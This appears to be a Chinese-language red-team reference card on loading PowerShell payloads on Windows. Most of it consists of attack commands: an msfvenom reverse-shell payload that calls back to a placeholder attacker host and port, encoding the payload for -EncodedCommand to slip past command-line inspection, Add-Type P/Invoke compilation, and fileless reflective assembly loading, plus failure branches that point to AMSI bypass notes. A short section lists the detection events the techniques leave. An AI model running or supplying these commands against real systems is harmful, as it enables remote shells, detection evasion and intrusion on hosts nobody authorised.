# PowerShell 加载方式（R-SHC-10）

- 服务：PowerShell 命令行与程序集加载（Windows 载荷） ｜ 端口：`<LPORT>`/tcp（载荷回连） ｜ 动作：用 `-EncodedCommand`、`Add-Type` 与反射加载执行 PowerShell/.NET 载荷 ｜ 工具：`powershell.exe`、`msfvenom`、.NET 反射（`Assembly.Load`、`Convert.FromBase64String`） ｜ 适用系统与版本：Windows PowerShell 5.1 / PowerShell 7.x ｜ 前提：目标允许执行 PowerShell；授权范围内 ｜ 占位符：`<LHOST>`、`<LPORT>`、`<BASE64_COMMAND>`、`<SHELLCODE_B64>` ｜ 证据状态：文档核对

## -EncodedCommand

`msfvenom -p windows/x64/shell_reverse_tcp LHOST=<LHOST> LPORT=<LPORT> -f psh -o payload.ps1`
条件：需要先生成 x64 Windows 反连 PowerShell 载荷脚本时使用。
作用：`-p` 选载荷，`LHOST`/`LPORT` 为回连地址与端口，`-f psh` 输出 PowerShell 脚本，`-o` 写入 `payload.ps1`。

`[Convert]::ToBase64String([Text.Encoding]::Unicode.GetBytes([IO.File]::ReadAllText('payload.ps1')))`
条件：在 PowerShell 中对 `payload.ps1` 的脚本内容做编码，得到 `<BASE64_COMMAND>` 时使用。
作用：`ReadAllText` 读入脚本文本，`[Text.Encoding]::Unicode` 按 UTF-16LE 取字节，`ToBase64String` 输出 Base64 字符串。

`powershell.exe -NoProfile -EncodedCommand <BASE64_COMMAND>`
条件：已有 UTF-16LE + Base64 编码的命令串，需要避开命令行明文特征时使用。
作用：`-EncodedCommand` 只接受 UTF-16LE 的 Base64（不是 UTF-8），`-NoProfile` 跳过用户配置文件；编码错会报 `Cannot process the command because ...`。这是命令行层面的绕过，不影响 AMSI/脚本块日志的检测面。

## Add-Type 与反射加载

`Add-Type -TypeDefinition 'using System; using System.Runtime.InteropServices; public class W { ... }'`
条件：需要动态编译 C# 调用 Win32 API（如 P/Invoke）时使用；依赖 .NET 编译器，路径/权限受限时失败。
作用：`-TypeDefinition` 接收 C# 源码并在内存中编译加载；会触发脚本块日志与 `Microsoft-Windows-PowerShell` 事件。

`[System.Reflection.Assembly]::Load([Convert]::FromBase64String('<SHELLCODE_B64>')).EntryPoint.Invoke($null, @())`
条件：已持有 Base64 编码的 .NET 程序集字节时使用；从内存加载、不落盘。
作用：`FromBase64String` 还原字节，`Assembly.Load(byte[])` 加载程序集，`EntryPoint.Invoke($null, @())` 调用其入口点。`Assembly.Load` 加载的是 .NET 程序集（不是裸 shellcode），裸 shellcode 需 P/Invoke 改页保护后调用。

## 预期输出与失败分支

- `-EncodedCommand` 立即退出无输出：编码不是 UTF-16LE 或参数名不完整（`-NoProfile` 等可试）。
- `Add-Type` 失败：缺 csc/受约束语言模式，换反射或原生加载器。
- AMSI 拦截：见 [检测观测.md](检测观测.md) 与 [AMSI 架构与绕过](../../../检测响应/终端检测机制深挖/AMSI架构与绕过/README.md)。

## 对应检测观测

- PowerShell 4103/4104（脚本块日志）、4688 进程命令行含 `-EncodedCommand`、AMSI 扫描事件、`Add-Type` 编译痕迹（`csc.exe`）。

## 来源与许可

- 项目自行补写，MIT 许可；PowerShell 参数说明依据 Microsoft 官方文档（CC BY 4.0），本卡为文档核对、未在 Windows 实机执行。
